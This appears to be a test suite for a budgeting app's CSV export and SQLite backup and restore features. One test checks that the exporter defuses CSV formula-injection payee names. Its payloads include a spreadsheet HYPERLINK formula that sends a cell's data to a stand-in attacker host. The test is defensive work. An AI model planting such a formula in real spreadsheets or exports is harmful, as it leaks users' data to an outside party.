import { Effect } from "effect";
import { parse as csvParse } from "csv-parse/sync";
import { DatabaseSync } from "node:sqlite";
import { beforeEach, describe, expect, it } from "@effect/vitest";
import { replaceBackup } from "../src/imports/export.ts";
import { damageTable, reopen, scratch, present } from "./helpers.ts";
import type { BookInput, Scratch } from "./helpers.ts";

let s: Scratch;

let book: string;

let account: string;

let food: { readonly id: string };

let bills: { readonly id: string };

let folder: string;

const inFile = (file: string, sql: string) => {
  const client = new DatabaseSync(file, { enableForeignKeyConstraints: false });
  client.exec(sql);
  client.close();
};

beforeEach(() =>
  Effect.gen(function* setUp() {
    s = yield* scratch;
    folder = yield* s.files.makeTempDirectoryScoped({ prefix: "reeve-export-" });
    book = (yield* s.call("create_book", { name: "Test" })).id;
    account = (yield* s.call("create_account", { book, name: "Checking" })).id;
    const groups = yield* s.call("list_categories", { book });
    food = present(present(groups[0]).categories.find((c) => c.name === "Food"));
    bills = present(present(groups[0]).categories.find((c) => c.name === "Bills"));
  }),
);

const exported = Effect.fnUntraced(function* exported(
  input: Partial<BookInput<"export_transactions">> = {},
) {
  return csvParse<Record<string, string>>(
    yield* s.call("export_transactions", { book, ...input }),
    {
      columns: true,
    },
  );
});

describe("CSV export", () => {
  const payeeCell = Effect.fnUntraced(function* payeeCell(
    payee: string,
    amount: BookInput<"create_transaction">["amount"] = 10_000,
  ) {
    yield* s.call("create_transaction", { book, account, date: "2026-01-01", amount, payee });
    return present((yield* exported())[0]);
  });

  it.effect.each<[string]>([
    ['=HYPERLINK("http://attacker/?d="&B2,"x")'],
    ["=1+1"],
    ["+1+1"],
    ["-2+3"],
    ["@SUM(1+1)"],
  ])("prefixes a payee starting with %j with a single quote", ([payload]) =>
    Effect.gen(function* prefixesAPayeeStartingWithWith() {
      expect((yield* payeeCell(payload)).Payee).toBe(`'${payload}`);
    }),
  );

  it.effect("does not prefix payees without a leading trigger character", () =>
    Effect.gen(function* doesNotPrefixPayeesWithoutA() {
      expect((yield* payeeCell("Acme Corp")).Payee).toBe("Acme Corp");
    }),
  );

  it.effect("does not prefix negative numeric amounts", () =>
    Effect.gen(function* doesNotPrefixNegativeNumericAmounts() {
      expect((yield* payeeCell("Acme", -2500)).Amount).toBe("-25");
    }),
  );

  it.effect("writes Actual's columns, splits as a total and their parts", () =>
    Effect.gen(function* writesActualSColumnsSplitsAs() {
      yield* s.call("create_transaction", {
        book,
        account,
        date: "2026-01-02",
        amount: -4250,
        payee: "Grocer",
        category: food.id,
        notes: "weekly",
        cleared: true,
      });
      yield* s.call("create_transaction", {
        book,
        account,
        date: "2026-01-03",
        amount: -3000,
        payee: "Store",
        splits: [
          { category: food.id, amount: -1000, memo: "snacks" },
          { category: bills.id, amount: -2000 },
        ],
      });
      const csv = yield* s.call("export_transactions", { book, account });
      expect(csv.split("\n")[0]).toBe(
        "Account,Date,Payee,Notes,Category_Group,Category,Amount,Split_Amount,Cleared",
      );
      expect(yield* exported({ account })).toEqual([
        {
          Account: "Checking",
          Date: "2026-01-03",
          Payee: "Store",
          Notes: "(SPLIT INTO 2) ",
          Category_Group: "",
          Category: "",
          Amount: "0",
          Split_Amount: "-30",
          Cleared: "Not cleared",
        },
        {
          Account: "Checking",
          Date: "2026-01-03",
          Payee: "Store",
          Notes: "(SPLIT 1 OF 2) snacks",
          Category_Group: "Usual Expenses",
          Category: "Food",
          Amount: "-10",
          Split_Amount: "0",
          Cleared: "Not cleared",
        },
        {
          Account: "Checking",
          Date: "2026-01-03",
          Payee: "Store",
          Notes: "(SPLIT 2 OF 2) ",
          Category_Group: "Usual Expenses",
          Category: "Bills",
          Amount: "-20",
          Split_Amount: "0",
          Cleared: "Not cleared",
        },
        {
          Account: "Checking",
          Date: "2026-01-02",
          Payee: "Grocer",
          Notes: "weekly",
          Category_Group: "Usual Expenses",
          Category: "Food",
          Amount: "-42.5",
          Split_Amount: "0",
          Cleared: "Cleared",
        },
      ]);
      expect(yield* exported({ account, from: "2026-01-03" })).toHaveLength(3);
    }),
  );
});

describe("book backup", () => {
  it.effect("writes a backup and restores it as a new book", () =>
    Effect.gen(function* writesABackupAndRestoresIt() {
      yield* s.call("create_transaction", {
        book,
        account,
        date: "2026-01-02",
        amount: -4250,
        payee: "Grocer",
        category: food.id,
      });
      yield* s.call("set_budget", { book, month: "2026-01", category: food.id, amount: 10_000 });
      const path = s.path.join(folder, "backup.sqlite");
      const written = yield* s.call("export_book", { book, path });
      expect(written.path).toBe(path);
      expect(written.bytes).toBeGreaterThan(0);
      const restored = yield* s.call("restore_book", { path });
      expect(restored.id).toBe("test-2");
      expect(restored.settings.name).toBe("Test");
      const page = yield* s.call("list_transactions", { book: restored.id });
      expect(page.rows.map((row) => [row.payee, row.amount])).toEqual([["Grocer", -4250]]);
      const original = yield* s.call("get_budget", { book, month: "2026-01" });
      const copy = yield* s.call("get_budget", { book: restored.id, month: "2026-01" });
      expect(copy).toEqual(original);
      expect((yield* s.call("undo", { book: restored.id })).done).toBe(false);
      const renamed = yield* s.call("restore_book", { path, name: "Copy" });
      expect(renamed).toMatchObject({ id: "copy", settings: { name: "Copy" } });
    }),
  );

  it.effect("refuses to overwrite a file unless asked", () =>
    Effect.gen(function* refusesToOverwriteAFileUnless() {
      const path = s.path.join(folder, "backup.sqlite");
      yield* s.files.writeFileString(path, "x");
      expect((yield* s.fails("export_book", { book, path }))._tag).toBe("InvalidRequest");
      yield* s.call("export_book", { book, path, overwrite: true });
      expect(yield* s.files.exists(path)).toBe(true);
    }),
  );

  const backUpWithPhoto = Effect.fnUntraced(function* backUpWithPhoto() {
    const path = s.path.join(folder, "backup.sqlite");
    const receipt = s.path.join(s.home, "receipts", book, "r1");
    yield* s.files.makeDirectory(receipt, { recursive: true });
    const photo = s.path.join(receipt, "1-photo.jpg");
    yield* s.files.writeFileString(photo, "the first photo");
    yield* s.call("export_book", { book, path });
    const read = Effect.gen(function* read() {
      return {
        beside: (yield* s.files.readDirectory(folder)).toSorted(),
        bytes: yield* s.files.readFile(path),
        photo: yield* s.files.readFileString(s.path.join(`${path}.receipts`, "r1", "1-photo.jpg")),
      };
    });
    return { path, photo, read, before: yield* read };
  });

  it.effect("keeps the old backup when the book cannot be copied", () =>
    Effect.gen(function* keepsTheOldBackupWhenTheBookCannotBeCopied() {
      const { path, read, before } = yield* backUpWithPhoto();
      damageTable(yield* s.call("get_book", { book }), "tags");
      const damaged = yield* reopen(s.home);
      yield* damaged.fails("export_book", { book, path, overwrite: true });
      expect(yield* read).toEqual(before);
    }),
  );

  it.effect("keeps the old backup when a photo cannot be copied", () =>
    Effect.gen(function* keepsTheOldBackupWhenAPhotoCannotBeCopied() {
      const { path, photo, read, before } = yield* backUpWithPhoto();
      yield* s.files.chmod(photo, 0o000);
      yield* s.fails("export_book", { book, path, overwrite: true });
      expect(yield* read).toEqual(before);
    }),
  );

  it.effect("puts the old photos back when the new file cannot take its place", () =>
    Effect.gen(function* putsTheOldPhotosBack() {
      const { path, read, before } = yield* backUpWithPhoto();
      const staging = yield* s.files.makeTempDirectoryScoped({ prefix: "reeve-staged-" });
      const photos = s.path.join(staging, "receipts");
      yield* s.files.makeDirectory(photos);
      expect(() => {
        replaceBackup(
          { file: s.path.join(staging, "missing.sqlite"), photos },
          { file: path, photos: `${path}.receipts` },
          s.path.join(staging, "replaced"),
        );
      }).toThrow(/ENOENT/u);
      expect(yield* read).toEqual(before);
    }),
  );

  it.effect("replaces a backup and its photos, and leaves nothing else beside them", () =>
    Effect.gen(function* replacesABackupAndItsPhotos() {
      const { path, photo, read, before } = yield* backUpWithPhoto();
      yield* s.files.writeFileString(photo, "the second photo");
      yield* s.call("create_payee", { book, name: "Written later" });
      yield* s.call("export_book", { book, path, overwrite: true });
      const after = yield* read;
      expect(after).toMatchObject({ beside: before.beside, photo: "the second photo" });
      const { id } = yield* s.call("restore_book", { path });
      expect((yield* s.call("list_payees", { book: id })).map((payee) => payee.name)).toContain(
        "Written later",
      );
    }),
  );

  it.effect("says where the photos are when an export was killed while replacing a backup", () =>
    Effect.gen(function* saysWhereThePhotosAre() {
      const path = s.path.join(folder, "interrupted.sqlite");
      yield* s.call("export_book", { book, path });
      const left = `${path}.partial-abc123`;
      yield* s.files.makeDirectory(s.path.join(left, "replaced-receipts"), { recursive: true });
      const { message } = yield* s.fails("restore_book", { path });
      expect(message).toContain(s.path.join(left, "replaced-receipts"));
      expect(message).toContain(`${path}.receipts`);
      yield* s.call("export_book", { book, path, overwrite: true });
      yield* s.call("restore_book", { path });
      expect(yield* s.files.exists(`${path}.interrupted-abc123/replaced-receipts`)).toBe(true);
    }),
  );

  it.effect("refuses to write inside reeve's home, by any name", () =>
    Effect.gen(function* refusesToWriteInsideReevesHome() {
      const { file } = yield* s.call("get_book", { book });
      const link = s.path.join(folder, "home");
      yield* s.files.symlink(s.home, link);
      const linkToBook = s.path.join(folder, "book.sqlite");
      yield* s.files.symlink(file, linkToBook);
      for (const path of [
        file,
        s.path.join(link, "books", "test.sqlite"),
        linkToBook,
        s.path.join(s.home, "backup.sqlite"),
      ]) {
        const refused = yield* s.fails("export_book", { book, path, overwrite: true });
        expect(refused._tag).toBe("InvalidRequest");
        expect(refused.message).toContain("Give a path outside that folder");
      }
      yield* s.call("create_payee", { book, name: "Written after" });
      const later = yield* reopen(s.home);
      expect((yield* later.call("list_payees", { book })).map((payee) => payee.name)).toContain(
        "Written after",
      );
    }),
  );

  it.effect("refuses to replace a database another program has open", () =>
    Effect.gen(function* refusesToReplaceADatabaseInUse() {
      const path = s.path.join(folder, "other.sqlite");
      const other = new DatabaseSync(path);
      other.exec("PRAGMA journal_mode = WAL; CREATE TABLE t (x); INSERT INTO t VALUES (1)");
      const refused = yield* s.fails("export_book", { book, path, overwrite: true });
      expect(refused._tag).toBe("InvalidRequest");
      other.close();
    }),
  );

  it.effect("refuses a file that is no backup", () =>
    Effect.gen(function* refusesAFileThatIsNo() {
      const path = s.path.join(folder, "nope.sqlite");
      yield* s.files.writeFileString(path, "not a database");
      expect((yield* s.fails("restore_book", { path }))._tag).toBe("InvalidRequest");
      expect((yield* s.call("list_books")).map((b) => b.id)).toEqual(["test"]);
    }),
  );

  const backUpWithSchedule = Effect.fnUntraced(function* backUpWithSchedule() {
    yield* s.call("create_schedule", {
      book,
      account,
      amount: -500,
      date: "2030-01-01",
      frequency: "monthly",
    });
    const path = s.path.join(folder, "backup.sqlite");
    yield* s.call("export_book", { book, path });
    return path;
  });

  it.effect.each([
    ["schedules", "rules", "DELETE FROM rules"],
    ["postings", "accounts", "UPDATE postings SET account_id = 'gone'"],
  ] as const)("refuses a backup whose %s name a missing row of %s", ([table, parent, damage]) =>
    Effect.gen(function* refusesABrokenReference() {
      yield* s.call("create_transaction", { book, account, date: "2026-01-02", amount: -100 });
      const path = yield* backUpWithSchedule();
      inFile(path, damage);
      const read = Effect.gen(function* read() {
        return {
          backup: yield* s.files.readFile(path),
          files: (yield* s.files.readDirectory(s.home, { recursive: true })).toSorted(),
          listed: yield* s.call("list_books"),
        };
      });
      const before = yield* read;
      const refused = yield* s.fails("restore_book", { path });
      expect(refused._tag).toBe("InvalidRequest");
      expect(refused.message).toContain(`"${table}" that name a missing row of "${parent}"`);
      expect(yield* read).toEqual(before);
    }),
  );

  it.effect.each([
    [
      "the index of a table others name is damaged",
      (file: string) => {
        damageTable({ file }, "sqlite_autoindex_rules_1");
      },
    ],
    [
      "a table it does not copy is damaged",
      (file: string) => {
        damageTable({ file }, "bank_links");
      },
    ],
    [
      "broken references are in rows it does not copy",
      (file: string) => {
        inFile(
          file,
          `INSERT INTO bank_links (account_id, connection_id, provider_account_id, history_start, status)
             VALUES ('gone', 'gone', 'x', 0, 'new')`,
        );
      },
    ],
    [
      "broken references are in a table reeve does not have",
      (file: string) => {
        inFile(
          file,
          `CREATE TABLE extra (account_id TEXT REFERENCES accounts (id));
             INSERT INTO extra VALUES ('gone')`,
        );
      },
    ],
  ] as const)("restores all of a backup when %s", ([, damage]) =>
    Effect.gen(function* restoresAllOfTheBackup() {
      yield* s.call("create_transaction", { book, account, date: "2026-01-02", amount: -100 });
      const path = yield* backUpWithSchedule();
      damage(path);
      const { id } = yield* s.call("restore_book", { path });
      expect(yield* s.call("export_transactions", { book: id })).toEqual(
        yield* s.call("export_transactions", { book }),
      );
      expect(yield* s.call("list_schedules", { book: id })).toEqual(
        yield* s.call("list_schedules", { book }),
      );
    }),
  );
});
